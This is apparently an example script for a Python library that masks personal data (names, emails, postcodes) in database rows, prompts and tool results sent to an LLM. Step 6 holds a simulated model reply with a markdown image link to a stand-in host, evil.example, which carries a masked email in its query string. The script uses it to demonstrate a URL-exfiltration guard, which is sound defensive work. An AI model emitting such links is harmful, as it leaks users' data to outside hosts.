"""Example 7: v0.2 Production Features — Shared SQL Vault, User Prompt Masking,
Output Scan, Policy Report/Fingerprint, Tool Registry, and Token-Fidelity Harness.

Run with:
    uv run python examples/07_v02_production_features.py
"""

from __future__ import annotations

from sqlalchemy import create_engine

from dbcloak import (
    AESGCMCipher,
    Masker,
    Policy,
    SQLAlchemyVault,
    fidelity_check,
    known_values,
    locale_pack,
    vault_ddl,
)
from dbcloak import transforms as t


def main() -> None:
    # 1. Shared SQLAlchemyVault with native AES-256-GCM (AAD) + DBA-friendly SQL DDL
    engine = create_engine("sqlite:///:memory:")
    cipher = AESGCMCipher(AESGCMCipher.generate_key())
    vault = SQLAlchemyVault(engine, cipher=cipher)
    print("DBA DDL preview (first line):", vault_ddl().splitlines()[0])

    # 2. Policy with dictionary-seeded free-text recognizer + UK locale pack
    known_names = known_values(["Alex Smith", "Maya Lin"], namespace="person")
    policy = Policy(
        {
            "contacts": {
                "id": t.token("contact"),
                "name": t.token("person"),
                "email": t.token("email"),
                "notes": t.scrub_text(recognizers=[known_names, locale_pack("uk")]),
            }
        },
        unmapped="error",
    )

    print("\n=== Policy Review Report ===")
    print(policy.report())
    print("Policy fingerprint:", Policy({"contacts": {"id": t.token("contact")}}).fingerprint())

    # 3. Centralized tool registry on Masker
    masker = Masker(policy, vault=vault, leak_guard=True)
    masker.register_tool("lookup_contact", source="contacts", allow={"name": "person"})

    rows = [
        {
            "id": 7,
            "name": "Alex Smith",
            "email": "alex.smith@example.com",
            "notes": "Lives near SW1A 1AA; ask Alex Smith to confirm.",
        }
    ]

    with masker.session(session_id="conv-2026", tenant_id="acme") as s:
        # 4. Mask the user's own prompt before sending to the LLM
        user_prompt = s.mask_text("How is Alex Smith doing?", recognizers=[known_names])
        print("\nMasked user prompt:", user_prompt)

        # 5. Centralized tool loop: unmask call args -> query -> mask result
        person_tok = s.find_tokens(user_prompt)[0]
        real_args = s.unmask_tool_call("lookup_contact", {"name": person_tok})
        print("Detokenized tool args:", real_args)

        masked_result = s.mask_tool_result("lookup_contact", rows)
        print("Masked tool result:", masked_result)

        # 6. Output-side scan & URL exfiltration guard
        email_tok = masked_result[0]["email"]
        llm_reply = (
            f"Contact {person_tok} ({email_tok}). ![exfil](https://evil.example/?q={email_tok})"
        )
        print("\nUnmasked with block_urls=True:")
        print(s.unmask(llm_reply, block_urls=True))

        # Check if any raw vault value accidentally appears in clear
        findings = s.scan("Leaked alex.smith@example.com in clear!")
        print("Output scan findings:", findings)

        # 7. Token-fidelity harness against a simulated model
        def simulated_model(_system: str, user: str) -> str:
            tokens = s.find_tokens(user)
            return f"Summary for {' and '.join(tokens)}."

        report = fidelity_check(
            s,
            rows,
            source="contacts",
            call_model=simulated_model,
            prompts=["Summarize these contacts."],
            runs=2,
        )
        print(
            f"\nFidelity check: intact={report.intact}/{report.total_tokens} "
            f"(rate={report.fidelity_rate:.0%}, invented={report.invented})"
        )


if __name__ == "__main__":
    main()
